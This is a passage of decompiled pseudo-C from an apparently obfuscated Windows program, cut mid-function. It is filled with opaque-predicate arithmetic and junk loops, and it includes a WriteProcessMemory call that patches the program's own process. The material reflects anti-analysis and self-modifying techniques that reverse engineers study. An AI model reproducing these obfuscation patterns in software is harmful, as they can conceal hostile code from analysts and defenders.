                              (local_4c ^ 0x9ffb5b6e) * -0x33397291 >> 0xd) + 1) &
                   (bVar38 | uVar15 + 0xfb2e89f4 + (uVar15 ^ uVar15 + 0xfb2e89f4) * -0x4d1760b ==
                             uVar16 + 0xfb2e89f4 + (uVar16 ^ uVar16 + 0xfb2e89f4) * -0x4d1760b))) {
          *(undefined8 *)((longlong)puVar27 + -8) = 0x14005af8b;
          lVar9 = FUN_1400a69b0();
          lVar9 = -lVar9;
          puVar17 = (uint *)((longlong)puVar27 + lVar9);
          *(undefined8 *)((longlong)puVar27 + lVar9 + -8) = 0x14005af9b;
          lVar10 = FUN_1400a69b0();
          lVar10 = -lVar10;
          pdVar21 = (double *)((longlong)puVar27 + lVar10 + lVar9);
          *(undefined8 *)((longlong)puVar27 + lVar10 + lVar9 + -8) = 0x14005afab;
          lVar11 = FUN_1400a69b0();
          lVar11 = -lVar11;
          *puVar17 = 0xd12fae25;
          uVar15 = (*puVar17 ^ 0x6181aa5c) * -0x61c8864f;
          uVar15 = uVar15 ^ uVar15 >> 7;
          *pdVar21 = (double)(int)uVar15;
          *puVar17 = (uint)(longlong)*pdVar21;
          *(undefined1 *)((longlong)puVar27 + lVar11 + lVar10 + lVar9) = 0x70;
          *(undefined1 *)((longlong)puVar27 + lVar11 + lVar10 + lVar9 + 1) = 0x33;
          *(undefined1 *)((longlong)puVar27 + lVar11 + lVar10 + lVar9 + 2) = 0x1f;
          *(undefined1 *)((longlong)puVar27 + lVar11 + lVar10 + lVar9 + 3) = 0x1c;
          uVar35 = CONCAT44(uVar15,uVar15);
          *(undefined8 *)((longlong)puVar27 + lVar11 + lVar10 + lVar9 + -8) = 0x14005b005;
          lVar12 = FUN_1400a69b0();
          puVar26 = (undefined1 *)((longlong)puVar27 + -lVar12 + lVar11 + lVar10 + lVar9);
          *(undefined8 *)((longlong)puVar27 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
        }
        uVar15 = local_44 ^ (uint)&local_45 ^ 0xeeb174b7;
        uVar16 = uVar15 + 0x17bd399b;
        uStack_154 = (uVar16 + (uVar15 ^ uVar16) * 0x17bd399b >> 0xd & 1) == 0;
        if (!(bool)uStack_154) {
          uVar15 = 0;
          do {
            uVar15 = uVar15 + 1;
          } while (uVar15 < ((uint)&local_45 & 3) + 1);
          uStack_158 = 0;
        }
        uStack_15c = (((local_44 ^ (uint)&local_45) + 0x3fb62b21 ^ 0x32962c5d) * 0xd20077d >> 0x17 &
                     1) == 0;
        if (!(bool)uStack_15c) {
          uVar33 = (ulonglong)(((uint)&local_45 & 3) + 1);
          uVar15 = 0;
          puVar25 = puVar26;
          do {
            uVar20 = (uint)&local_45;
            uVar16 = local_4c ^ uVar20 ^ 0x6c774685;
            uVar16 = DAT_1400c3820 +
                     uVar16 + 0xb31cae96 + (uVar16 ^ uVar16 + 0xb31cae96) * -0x4ce35169;
            bVar13 = (byte)DAT_1400c3820 ^ (byte)&local_45;
            bVar38 = ((ulonglong)
                      ((local_4c << (bVar13 & 0x1f) | local_4c >> 0x20 - (bVar13 & 0x1f)) ^
                      (local_4c << (bVar13 & 0x1f) | local_4c >> 0x20 - (bVar13 & 0x1f))) *
                     0xd52cc53) % 0xfff1 ==
                     ((ulonglong)(0 << (bVar13 & 0x1f) | 0U >> 0x20 - (bVar13 & 0x1f)) * 0xd52cc53)
                     % 0xfff1;
            if ((((local_4c ^ uVar20) + 0xf42b1f46 ^ 0x55554b) * 0x2cfe4a0d >> 0x16 & 1) == 0) {
              bVar38 = bVar38 && ((local_4c ^ 0x42b6981d) * 0x71351e80 ^
                                 (local_4c ^ 0x42b6981d) * 0x44e26a3d >> 0xd) ==
                                 ((local_4c ^ 0x42b6981d) * 0x71351e80 ^
                                 (local_4c ^ 0x42b6981d) * 0x44e26a3d >> 0xd);
            }
            uVar20 = local_4c + 0x830774e2 ^ 0xf8d3765c;
            uVar30 = local_4c + 0x830774e2 ^ 0xf8d3765c;
            uVar28 = local_4c ^ 0x2de68840;
            uVar19 = local_4c ^ 0x2de68840;
            puVar26 = puVar25;
            DAT_1400c3820 = uVar16;
            if (!(bool)((bVar38 | (uVar20 * -0x5fea0800 | uVar20 * 0x7bd402bf >> 0x15) ==
                                  (uVar30 * -0x5fea0800 | uVar30 * 0x7bd402bf >> 0x15) + 1) &
                       (bVar38 | uVar28 + 0x6dae22d5 + (uVar28 ^ uVar28 + 0x6dae22d5) * 0x6dae22d5
                                 == uVar19 + 0x6dae22d5 +
                                    (uVar19 ^ uVar19 + 0x6dae22d5) * 0x6dae22d5))) {
              *(undefined8 *)(puVar25 + -8) = 0x14005b33e;
              lVar9 = FUN_1400a69b0();
              lVar9 = -lVar9;
              puVar17 = (uint *)(puVar25 + lVar9);
              *(undefined8 *)(puVar25 + lVar9 + -8) = 0x14005b34e;
              lVar10 = FUN_1400a69b0();
              lVar10 = -lVar10;
              pdVar21 = (double *)(puVar25 + lVar10 + lVar9);
              *(undefined8 *)(puVar25 + lVar10 + lVar9 + -8) = 0x14005b35e;
              lVar11 = FUN_1400a69b0();
              lVar11 = -lVar11;
              *puVar17 = 0x2d16af81;
              uVar16 = (*puVar17 ^ 0x2f4f7d87) * -0x61c8864f;
              uVar16 = uVar16 ^ uVar16 >> 7;
              *pdVar21 = (double)(int)uVar16;
              *puVar17 = (uint)(longlong)*pdVar21;
              puVar25[lVar11 + lVar10 + lVar9] = 0x4c;
              puVar25[lVar11 + lVar10 + lVar9 + 1] = 0x14;
              puVar25[lVar11 + lVar10 + lVar9 + 2] = 0x19;
              puVar25[lVar11 + lVar10 + lVar9 + 3] = 0x38;
              uVar35 = CONCAT44(uVar16,uVar16);
              *(undefined8 *)(puVar25 + lVar11 + lVar10 + lVar9 + -8) = 0x14005b3b8;
              lVar12 = FUN_1400a69b0();
              puVar26 = puVar25 + -lVar12 + lVar11 + lVar10 + lVar9;
              *(undefined8 *)(puVar25 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
            }
            uVar15 = uVar15 + 1;
            uStack_160 = uVar15 < (uint)uVar33;
            puVar25 = puVar26;
          } while ((bool)uStack_160);
          uStack_160 = 0;
        }
        local_58[0] = (int)local_58 + 0x237edf8b;
        uVar15 = local_44 ^ (uint)&local_45 ^ 0xe85ea279;
        uVar16 = uVar15 + 0xf6ce215e;
        uStack_164 = (uVar16 + (uVar15 ^ uVar16) * -0x931dea1 >> 0x1e & 1) == 0;
        if (!(bool)uStack_164) {
          uVar15 = local_4c ^ (uint)&local_45 ^ 0x79f4f322;
          puVar25 = puVar26;
          if (((uVar15 + 0x9e90304f + (uVar15 ^ uVar15 + 0x9e90304f) * -0x616fcfb1 >> 0xd & 1) == 0
              && ((local_4c ^ 0xc9f0b7f2) * -0x4b912b80 ^
                 (local_4c ^ 0xc9f0b7f2) * 0x4568dda9 >> 0xd) !=
                 ((local_4c ^ 0xc9f0b7f2) * -0x4b912b80 ^
                 (local_4c ^ 0xc9f0b7f2) * 0x4568dda9 >> 0xd)) &&
              (((local_4c ^ 0x5948948a) * -0x240e2680 ^ (local_4c ^ 0x5948948a) * 0x31b7e3b3 >> 0xd)
               != ((local_4c ^ 0x5948948a) * -0x240e2680 ^
                  (local_4c ^ 0x5948948a) * 0x31b7e3b3 >> 0xd) + 1 ||
              ((local_4c ^ 0xc246e9ea) * 0x5c541180 ^ (local_4c ^ 0xc246e9ea) * 0x52b8a823 >> 0xd)
              != ((local_4c ^ 0xc246e9ea) * 0x5c541180 ^ (local_4c ^ 0xc246e9ea) * 0x52b8a823 >> 0xd
                 ))) {
            *(undefined8 *)(puVar26 + -8) = 0x14005b5d6;
            lVar9 = FUN_1400a69b0();
            lVar9 = -lVar9;
            puVar17 = (uint *)(puVar26 + lVar9);
            *(undefined8 *)(puVar26 + lVar9 + -8) = 0x14005b5e6;
            lVar10 = FUN_1400a69b0();
            lVar10 = -lVar10;
            pdVar21 = (double *)(puVar26 + lVar10 + lVar9);
            *(undefined8 *)(puVar26 + lVar10 + lVar9 + -8) = 0x14005b5f6;
            lVar11 = FUN_1400a69b0();
            lVar11 = -lVar11;
            *puVar17 = 0x7e97a93b;
            uVar15 = (*puVar17 ^ 0x793eca8a) * -0x61c8864f;
            uVar15 = uVar15 ^ uVar15 >> 7;
            *pdVar21 = (double)(int)uVar15;
            *puVar17 = (uint)(longlong)*pdVar21;
            puVar26[lVar11 + lVar10 + lVar9] = 0x3d;
            puVar26[lVar11 + lVar10 + lVar9 + 1] = 0x70;
            puVar26[lVar11 + lVar10 + lVar9 + 2] = 0x73;
            puVar26[lVar11 + lVar10 + lVar9 + 3] = 0x34;
            uVar35 = CONCAT44(uVar15,uVar15);
            *(undefined8 *)(puVar26 + lVar11 + lVar10 + lVar9 + -8) = 0x14005b650;
            lVar12 = FUN_1400a69b0();
            puVar25 = puVar26 + -lVar12 + lVar11 + lVar10 + lVar9;
            *(undefined8 *)(puVar26 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
          }
          puStack_2b8 = &LAB_14005b67e;
          uVar15 = 0;
          do {
            uVar15 = uVar15 + 1;
            uStack_168 = uVar15 < ((uint)&local_45 & 3) + 1;
          } while ((bool)uStack_168);
          uVar16 = local_4c * 0x9e37 + 0x7f9e;
          uVar15 = local_4c * 0x9e37 + 0xe72b;
          bVar38 = ((uVar16 ^ (uVar16 & 0xffff) >> 7) * 0xf301 + 0x3af0 & 0xffff) ==
                   ((uVar15 ^ (uVar15 & 0xffff) >> 7) * 0xf301 + 0xf7b4 & 0xffff);
          uVar15 = local_4c + 0x67a9e5a5 ^ 0x992daceb;
          uVar16 = local_4c + 0x67a9e5a5 ^ 0x992daceb;
          if ((((local_4c ^ (uint)&local_45) + 0x9167ee93 ^ 0xebe) * 0x7016800 >> 0xd & 1) == 0) {
            bVar38 = bVar38 && (uVar15 * 0x224a7800 | uVar15 * -0x17bb6b1 >> 0x15) ==
                               (uVar16 * 0x224a7800 | uVar16 * -0x17bb6b1 >> 0x15);
          }
          uVar15 = local_4c + 0xe561b16a ^ 0xfa587ead;
          uVar16 = local_4c + 0xe561b16a ^ 0xfa587ead;
          uVar20 = local_4c ^ 0xdeeac33d;
          uVar30 = local_4c ^ 0xdeeac33d;
          puVar26 = puVar25;
          if (!(bool)((bVar38 | (uVar15 * -0x3181c800 | uVar15 * 0x1f39cfc7 >> 0x15) ==
                                (uVar16 * -0x3181c800 | uVar16 * 0x1f39cfc7 >> 0x15) + 1) &
                     (bVar38 | uVar20 + 0x756c3034 + (uVar20 ^ uVar20 + 0x756c3034) * 0x756c3035 ==
                               uVar30 + 0x756c3034 + (uVar30 ^ uVar30 + 0x756c3034) * 0x756c3035)))
          {
            *(undefined8 *)(puVar25 + -8) = 0x14005b845;
            lVar9 = FUN_1400a69b0();
            lVar9 = -lVar9;
            puVar17 = (uint *)(puVar25 + lVar9);
            *(undefined8 *)(puVar25 + lVar9 + -8) = 0x14005b855;
            lVar10 = FUN_1400a69b0();
            lVar10 = -lVar10;
            pdVar21 = (double *)(puVar25 + lVar10 + lVar9);
            *(undefined8 *)(puVar25 + lVar10 + lVar9 + -8) = 0x14005b865;
            lVar11 = FUN_1400a69b0();
            lVar11 = -lVar11;
            *puVar17 = 0xd62a5538;
            uVar15 = (*puVar17 ^ 0xa3e96ca1) * -0x61c8864f;
            uVar15 = uVar15 ^ uVar15 >> 7;
            *pdVar21 = (double)(int)uVar15;
            *puVar17 = (uint)(longlong)*pdVar21;
            puVar25[lVar11 + lVar10 + lVar9] = 2;
            puVar25[lVar11 + lVar10 + lVar9 + 1] = 0x4f;
            puVar25[lVar11 + lVar10 + lVar9 + 2] = 0x50;
            puVar25[lVar11 + lVar10 + lVar9 + 3] = 0x6c;
            uVar35 = CONCAT44(uVar15,uVar15);
            *(undefined8 *)(puVar25 + lVar11 + lVar10 + lVar9 + -8) = 0x14005b8bf;
            lVar12 = FUN_1400a69b0();
            puVar26 = puVar25 + -lVar12 + lVar11 + lVar10 + lVar9;
            *(undefined8 *)(puVar25 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
          }
        }
        uVar15 = local_44 ^ (uint)&local_45 ^ 0xb66fce7f;
        uStack_16c = ((uVar15 * -0x7911b80 ^ uVar15 * -0x7a0f2237 >> 0xd) >> 9 & 1) == 0;
        puVar25 = puVar26;
        if (!(bool)uStack_16c) {
          uVar15 = 0;
          do {
            uVar15 = uVar15 + 1;
            uStack_170 = uVar15 < ((uint)&local_45 & 3) + 1;
          } while ((bool)uStack_170);
          uVar20 = (uint)&local_45;
          uVar15 = local_4c ^ uVar20 ^ 0x8e63cba;
          lVar9 = (ulonglong)local_4c +
                  (ulonglong)
                  (uVar15 + 0x99f7f9e4 + (uVar15 ^ uVar15 + 0x99f7f9e4) * -0x6608061b & 0x3ff) *
                  0x1fd;
          uVar33 = ((ulonglong)local_4c +
                   (ulonglong)
                   (((local_4c ^ uVar20) + 0x1087b730 ^ 0x16b0d235) * -0x79c89afb >> 0x15 & 0x3ff) *
                   0x1fd) * 0x1c;
          uVar32 = uVar33 % 0x1fd + lVar9 * 4 + ((ulonglong)(lVar9 * 4) / 0x1fd) * -0x1fd;
          auVar3._8_8_ = 0;
          auVar3._0_8_ = uVar32;
          bVar38 = (uVar33 + lVar9 * 4) % 0x1fd ==
                   uVar32 + SUB168(auVar3 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd;
          uVar15 = local_4c + 0x160474ae ^ 0x18a62faf;
          uVar16 = local_4c + 0x160474ae ^ 0x18a62faf;
          if (((local_4c ^ uVar20 ^ 0x7c59) * -0x1f0df3d >> 0xf & 1) == 0) {
            bVar38 = bVar38 && (uVar15 * 0x12d80800 | uVar15 * 0xea25b01 >> 0x15) ==
                               (uVar16 * 0x12d80800 | uVar16 * 0xea25b01 >> 0x15);
          }
          uVar15 = local_4c ^ 0xd65fbeb2;
          uVar16 = local_4c ^ 0xd65fbeb2;
          if (!(bool)((bVar38 | uVar15 + 0xb6ba431c + (uVar15 ^ uVar15 + 0xb6ba431c) * -0x4945bce3
                                == uVar16 + 0xb6ba431d +
                                   (uVar16 ^ uVar16 + 0xb6ba431c) * -0x4945bce3) &
                     (bVar38 | ((local_4c ^ 0xa6b32e0a) * -0x37714780 ^
                               (local_4c ^ 0xa6b32e0a) * 0x29911d71 >> 0xd) ==
                               ((local_4c ^ 0xa6b32e0a) * -0x37714780 ^
                               (local_4c ^ 0xa6b32e0a) * 0x29911d71 >> 0xd)))) {
            *(undefined8 *)(puVar26 + -8) = 0x14005bb81;
            lVar9 = FUN_1400a69b0();
            lVar9 = -lVar9;
            puVar17 = (uint *)(puVar26 + lVar9);
            *(undefined8 *)(puVar26 + lVar9 + -8) = 0x14005bb91;
            lVar10 = FUN_1400a69b0();
            lVar10 = -lVar10;
            pdVar21 = (double *)(puVar26 + lVar10 + lVar9);
            *(undefined8 *)(puVar26 + lVar10 + lVar9 + -8) = 0x14005bba1;
            lVar11 = FUN_1400a69b0();
            lVar11 = -lVar11;
            *puVar17 = 0xef40ef77;
            uVar15 = (*puVar17 ^ 0x6828d11f) * -0x61c8864f;
            uVar15 = uVar15 ^ uVar15 >> 7;
            *pdVar21 = (double)(int)uVar15;
            *puVar17 = (uint)(longlong)*pdVar21;
            puVar26[lVar11 + lVar10 + lVar9] = 0x7d;
            puVar26[lVar11 + lVar10 + lVar9 + 1] = 8;
            puVar26[lVar11 + lVar10 + lVar9 + 2] = 0x26;
            puVar26[lVar11 + lVar10 + lVar9 + 3] = 8;
            uVar35 = CONCAT44(uVar15,uVar15);
            *(undefined8 *)(puVar26 + lVar11 + lVar10 + lVar9 + -8) = 0x14005bbfb;
            lVar12 = FUN_1400a69b0();
            puVar25 = puVar26 + -lVar12 + lVar11 + lVar10 + lVar9;
            *(undefined8 *)(puVar26 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
          }
        }
        pFVar8 = pFStack_250;
        local_64 = (int)&local_64 + 0x8de2780f;
        uVar15 = local_44 ^ (uint)&local_45 ^ 0xabc1dd45;
        uVar16 = uVar15 + 0x517cce7b;
        uStack_174 = (uVar16 + (uVar15 ^ uVar16) * 0x517cce7b >> 0x15 & 1) == 0;
        if (!(bool)uStack_174) {
          uVar15 = 0;
          do {
            uVar15 = uVar15 + 1;
          } while (uVar15 < ((uint)&local_45 & 3) + 1);
          uStack_178 = 0;
        }
        uVar15 = local_44 ^ (uint)&local_45 ^ 0xc51fa442;
        uVar16 = uVar15 + 0x5c172ed7;
        uStack_17c = (uVar16 + (uVar15 ^ uVar16) * 0x5c172ed7 >> 0x1a & 1) == 0;
        if (!(bool)uStack_17c) {
          uVar15 = 0;
          do {
            uVar15 = uVar15 + 1;
          } while (uVar15 < ((uint)&local_45 & 3) + 1);
        }
        local_58[0] = (int)local_58 + 0x879d9393;
        *(undefined8 *)(puVar25 + -0x28) = 0x14005bdca;
        hProcess = GetCurrentProcess();
        uVar15 = local_44 ^ (uint)&local_45 ^ 0x4b8e6b8f;
        uVar16 = uVar15 + 0x4536e87a;
        bStack_184 = (uVar16 + (uVar15 ^ uVar16) * 0x4536e87b >> 0x10 & 1) == 0;
        if (!bStack_184) {
          uVar15 = 0;
          do {
            uVar15 = uVar15 + 1;
            bStack_188 = uVar15 < ((uint)&local_45 & 3) + 1;
          } while (bStack_188);
        }
        uVar20 = (uint)&local_45;
        uVar15 = local_4c ^ uVar20 ^ 0x9b679519;
        uVar33 = (((ulonglong)&local_45 & 0xffffffff) +
                 (ulonglong)
                 (((local_4c ^ uVar20) + 0x1c717721 ^ 0x683676d) * -0x650defb3 >> 0x15 & 0x3ff) *
                 0x3f1) * 0xb;
        uVar32 = ((ulonglong)local_4c +
                 (ulonglong)
                 (uVar15 + 0x9865b1d1 + (uVar15 ^ uVar15 + 0x9865b1d1) * -0x679a4e2f & 0x3ff) *
                 0x3f1) * 0x1b;
        bVar38 = (uVar33 + uVar32) % 0x3f1 == (uVar33 % 0x3f1 + uVar32 % 0x3f1) % 0x3f1;
        uVar15 = local_4c ^ 0x17c7a509;
        uVar16 = local_4c ^ 0x17c7a509;
        uVar20 = local_4c ^ uVar20 ^ 0xffeeb9eb;
        if ((uVar20 + 0x7e47d729 + (uVar20 ^ uVar20 + 0x7e47d729) * 0x7e47d729 >> 0x11 & 1) == 0) {
          bVar38 = bVar38 && uVar15 + 0xaca878ba + (uVar15 ^ uVar15 + 0xaca878ba) * -0x53578745 ==
                             uVar16 + 0xaca878ba + (uVar16 ^ uVar16 + 0xaca878ba) * -0x53578745;
        }
        uVar15 = local_4c ^ 0x64fd3fdf;
        uVar16 = local_4c ^ 0x64fd3fdf;
        uVar20 = local_4c + 0xdd403910 ^ 0xe47013d9;
        uVar30 = local_4c + 0xdd403910 ^ 0xe47013d9;
        puVar26 = puVar25;
        if (!(bool)((bVar38 | uVar15 + 0x4b304daa + (uVar15 ^ uVar15 + 0x4b304daa) * 0x4b304dab ==
                              uVar16 + 0x4b304dab + (uVar16 ^ uVar16 + 0x4b304daa) * 0x4b304dab) &
                   (bVar38 | (uVar20 * -0x7ea9b800 | uVar20 * 0x39302ac9 >> 0x15) ==
                             (uVar30 * -0x7ea9b800 | uVar30 * 0x39302ac9 >> 0x15)))) {
          *(undefined8 *)(puVar25 + -8) = 0x14005c120;
          lVar9 = FUN_1400a69b0();
          lVar9 = -lVar9;
          puVar17 = (uint *)(puVar25 + lVar9);
          *(undefined8 *)(puVar25 + lVar9 + -8) = 0x14005c130;
          lVar10 = FUN_1400a69b0();
          lVar10 = -lVar10;
          pdVar21 = (double *)(puVar25 + lVar10 + lVar9);
          *(undefined8 *)(puVar25 + lVar10 + lVar9 + -8) = 0x14005c140;
          lVar11 = FUN_1400a69b0();
          lVar11 = -lVar11;
          *puVar17 = 0xa7602692;
          uVar15 = (*puVar17 ^ 0xf61118a0) * -0x61c8864f;
          uVar15 = uVar15 ^ uVar15 >> 7;
          *pdVar21 = (double)(int)uVar15;
          *puVar17 = (uint)(longlong)*pdVar21;
          puVar25[lVar11 + lVar10 + lVar9] = 0x33;
          puVar25[lVar11 + lVar10 + lVar9 + 1] = 0x36;
          puVar25[lVar11 + lVar10 + lVar9 + 2] = 0x13;
          puVar25[lVar11 + lVar10 + lVar9 + 3] = 0x72;
          uVar35 = CONCAT44(uVar15,uVar15);
          *(undefined8 *)(puVar25 + lVar11 + lVar10 + lVar9 + -8) = 0x14005c19c;
          lVar12 = FUN_1400a69b0();
          puVar26 = puVar25 + -lVar12 + lVar11 + lVar10 + lVar9;
          *(undefined8 *)(puVar25 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
        }
        if ((((local_44 ^ (uint)&local_45) + 0xbf77429 ^ 0xb2a1fa8c) * -0x4b8ad800 >> 0xe & 1) != 0)
        {
          puStack_308 = &LAB_14005c23d;
          uVar15 = 0;
          do {
            uVar15 = uVar15 + 1;
            bStack_190 = uVar15 < ((uint)&local_45 & 3) + 1;
          } while (bStack_190);
        }
        uVar15 = (uint)&local_45;
        iVar6 = uVar15 * 2;
        iVar36 = uVar15 * uVar15;
        bVar38 = iVar6 * iVar6 * iVar6 * iVar6 * iVar6 +
                 iVar36 * iVar36 * uVar15 * -0xc + iVar36 * uVar15 * iVar36 * -0x14 == 0;
        uVar16 = local_4c + 0x532be93a ^ 0xca8924c7;
        uVar20 = local_4c + 0x532be93a ^ 0xca8924c7;
        uVar15 = (local_4c ^ uVar15 ^ 0x7775cabe) * -0x35b2c425;
        if (((uVar15 >> 0x1c ^ uVar15 >> 8) & 1) == 0) {
          bVar38 = bVar38 && (uVar16 * 0x166fe800 | uVar16 * -0x665d3203 >> 0x15) ==
                             (uVar20 * 0x166fe800 | uVar20 * -0x665d3203 >> 0x15);
        }
        uVar15 = local_4c + 0x8c0b9e94 ^ 0x273b1f42;
        uVar16 = local_4c + 0x8c0b9e94 ^ 0x273b1f42;
        puVar25 = puVar26;
        if (!(bool)((bVar38 | (uVar15 * -0x7bf14800 | uVar15 * -0x54cf7e29 >> 0x15) ==
                              (uVar16 * -0x7bf14800 | uVar16 * -0x54cf7e29 >> 0x15) + 1) &
                   (bVar38 | ((local_4c ^ 0x181663e8) * -0x555e80 ^
                             (local_4c ^ 0x181663e8) * 0x63ff5543 >> 0xd) ==
                             ((local_4c ^ 0x181663e8) * -0x555e80 ^
                             (local_4c ^ 0x181663e8) * 0x63ff5543 >> 0xd)))) {
          *(undefined8 *)(puVar26 + -8) = 0x14005c442;
          lVar9 = FUN_1400a69b0();
          lVar9 = -lVar9;
          puVar17 = (uint *)(puVar26 + lVar9);
          *(undefined8 *)(puVar26 + lVar9 + -8) = 0x14005c452;
          lVar10 = FUN_1400a69b0();
          lVar10 = -lVar10;
          pdVar21 = (double *)(puVar26 + lVar10 + lVar9);
          *(undefined8 *)(puVar26 + lVar10 + lVar9 + -8) = 0x14005c462;
          lVar11 = FUN_1400a69b0();
          lVar11 = -lVar11;
          *puVar17 = 0x227f4e5d;
          uVar15 = (*puVar17 ^ 0xdf541892) * -0x61c8864f;
          uVar15 = uVar15 ^ uVar15 >> 7;
          *pdVar21 = (double)(int)uVar15;
          *puVar17 = (uint)(longlong)*pdVar21;
          puVar26[lVar11 + lVar10 + lVar9] = 0x62;
          puVar26[lVar11 + lVar10 + lVar9 + 1] = 0x71;
          puVar26[lVar11 + lVar10 + lVar9 + 2] = 0x3b;
          puVar26[lVar11 + lVar10 + lVar9 + 3] = 0x34;
          uVar35 = CONCAT44(uVar15,uVar15);
          *(undefined8 *)(puVar26 + lVar11 + lVar10 + lVar9 + -8) = 0x14005c4be;
          lVar12 = FUN_1400a69b0();
          puVar25 = puVar26 + -lVar12 + lVar11 + lVar10 + lVar9;
          *(undefined8 *)(puVar26 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
        }
        local_58[0] = (int)local_58 + 0x2aecaa45;
        pcStack_3b0 = WriteProcessMemory_exref;
        *(ulonglong **)(puVar25 + -0x10) = &uStack_270;
        *(undefined8 *)(puVar25 + -0x38) = 0x14005c503;
        BStack_268 = WriteProcessMemory(hProcess,pFVar8,&uStack_234,SVar22,
                                        *(SIZE_T **)(puVar25 + -0x10));
        puStack_340 = &LAB_14005c518;
        uStack_194 = (((local_44 ^ (uint)&local_45) + 0x59e2b6db ^ 0x6921a3dc) * 0x18a83800 >> 0xe &
                     1) == 0;
        if (!(bool)uStack_194) {
          uVar15 = 0;
          do {
            uVar15 = uVar15 + 1;
          } while (uVar15 < ((uint)&local_45 & 3) + 1);
          puStack_348 = &LAB_14005c64a;
          uStack_198 = 0;
        }
        local_5c = (int)&local_5c + 0x54ec433;
        uVar15 = local_44 ^ (uint)&local_45 ^ 0x4147db80;
        uStack_19c = ((uVar15 * 0x10a8b80 ^ uVar15 * 0x1c021517 >> 0xd) >> 7 & 1) == 0;
        puVar26 = puVar25;
        if (!(bool)uStack_19c) {
          uVar16 = (uint)&local_45;
          uVar15 = (local_4c ^ uVar16) + 0xaaa70cd8 ^ 0x2cc826da;
          uVar20 = (local_4c ^ uVar16) + 0xaaa70cd8 ^ 0x2cc826da;
          bVar38 = (uVar15 * 0x79501800 | uVar15 * -0x7990d5fd >> 0x15) ==
                   (uVar20 * 0x79501800 | uVar20 * -0x7990d5fd >> 0x15);
          if ((((local_4c ^ uVar16) + 0x2d628de6 ^ 0xae9) * -0x1ac78800 >> 0xc & 1) == 0) {
            bVar38 = bVar38 && ((local_4c ^ 0x279ae5ec) * -0x5facb480 ^
                               (local_4c ^ 0x279ae5ec) * -0x4bf5969 >> 0xd) ==
                               ((local_4c ^ 0x279ae5ec) * -0x5facb480 ^
                               (local_4c ^ 0x279ae5ec) * -0x4bf5969 >> 0xd);
          }
          uVar15 = local_4c + 0x993007 ^ 0x11d54554;
          uVar16 = local_4c + 0x993007 ^ 0x11d54554;
          puVar24 = puVar25;
          if (!(bool)((bVar38 | (uVar15 * 0x63aa9800 | uVar15 * 0x114c7553 >> 0x15) ==
                                (uVar16 * 0x63aa9800 | uVar16 * 0x114c7553 >> 0x15) + 1) &
                     (bVar38 | ((local_4c ^ 0x75d198ce) * -0x34b39680 ^
                               (local_4c ^ 0x75d198ce) * -0x1c69672d >> 0xd) ==
                               ((local_4c ^ 0x75d198ce) * -0x34b39680 ^
                               (local_4c ^ 0x75d198ce) * -0x1c69672d >> 0xd)))) {
            *(undefined8 *)(puVar25 + -8) = 0x14005c80c;
            lVar9 = FUN_1400a69b0();
            lVar9 = -lVar9;
            puVar17 = (uint *)(puVar25 + lVar9);
            *(undefined8 *)(puVar25 + lVar9 + -8) = 0x14005c81c;
            lVar10 = FUN_1400a69b0();
            lVar10 = -lVar10;
            pdVar21 = (double *)(puVar25 + lVar10 + lVar9);
            *(undefined8 *)(puVar25 + lVar10 + lVar9 + -8) = 0x14005c82c;
            lVar11 = FUN_1400a69b0();
            lVar11 = -lVar11;
            *puVar17 = 0xc8b15a4d;
            uVar15 = (*puVar17 ^ 0x464ff331) * -0x61c8864f;
            uVar15 = uVar15 ^ uVar15 >> 7;
            *pdVar21 = (double)(int)uVar15;
            *puVar17 = (uint)(longlong)*pdVar21;
            puVar25[lVar11 + lVar10 + lVar9] = 0x46;
            puVar25[lVar11 + lVar10 + lVar9 + 1] = 0x57;
            puVar25[lVar11 + lVar10 + lVar9 + 2] = 0x1e;
            puVar25[lVar11 + lVar10 + lVar9 + 3] = 6;
            uVar35 = CONCAT44(uVar15,uVar15);
            *(undefined8 *)(puVar25 + lVar11 + lVar10 + lVar9 + -8) = 0x14005c886;
            lVar12 = FUN_1400a69b0();
            puVar24 = puVar25 + -lVar12 + lVar11 + lVar10 + lVar9;
            *(undefined8 *)(puVar25 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
          }
          uVar15 = 0;
          do {
            uVar15 = uVar15 + 1;
            uStack_1a0 = uVar15 < ((uint)&local_45 & 3) + 1;
          } while ((bool)uStack_1a0);
          puVar26 = puVar24;
          if (((local_58[2] ^ 0x2ca26b85) * 0x50b4ba80 ^
              (local_58[2] ^ 0x2ca26b85) * -0x6b5e968b >> 0xd) !=
              ((local_58[2] ^ 0x2ca26b85) * 0x50b4ba80 ^
              (local_58[2] ^ 0x2ca26b85) * -0x6b5e968b >> 0xd)) {
            uVar15 = local_4c ^ (uint)&local_45 ^ 0x8d4e3a2a;
            if (((uVar15 + 0xe10905ee + (uVar15 ^ uVar15 + 0xe10905ee) * -0x1ef6fa11 >> 0x11 & 1) ==
                 0 && ((local_4c ^ 0xf92aa989) * -0x1837b180 ^
                      (local_4c ^ 0xf92aa989) * 0x1fcf909d >> 0xd) !=
                      ((local_4c ^ 0xf92aa989) * -0x1837b180 ^
                      (local_4c ^ 0xf92aa989) * 0x1fcf909d >> 0xd)) &&
                (((local_4c ^ 0xf585e7e6) * -0x615ec180 ^
                 (local_4c ^ 0xf585e7e6) * 0x2b3d427d >> 0xd) !=
                 ((local_4c ^ 0xf585e7e6) * -0x615ec180 ^
                 (local_4c ^ 0xf585e7e6) * 0x2b3d427d >> 0xd) + 1 ||
                ((local_4c ^ 0x5941ec49) * -0x1b9e7780 ^
                (local_4c ^ 0x5941ec49) * -0x72373cef >> 0xd) !=
                ((local_4c ^ 0x5941ec49) * -0x1b9e7780 ^
                (local_4c ^ 0x5941ec49) * -0x72373cef >> 0xd))) {
              *(undefined8 *)(puVar24 + -8) = 0x14005ca76;
              lVar9 = FUN_1400a69b0();
              lVar9 = -lVar9;
              puVar17 = (uint *)(puVar24 + lVar9);
              *(undefined8 *)(puVar24 + lVar9 + -8) = 0x14005ca86;
              lVar10 = FUN_1400a69b0();
              lVar10 = -lVar10;
              pdVar21 = (double *)(puVar24 + lVar10 + lVar9);
              *(undefined8 *)(puVar24 + lVar10 + lVar9 + -8) = 0x14005ca96;
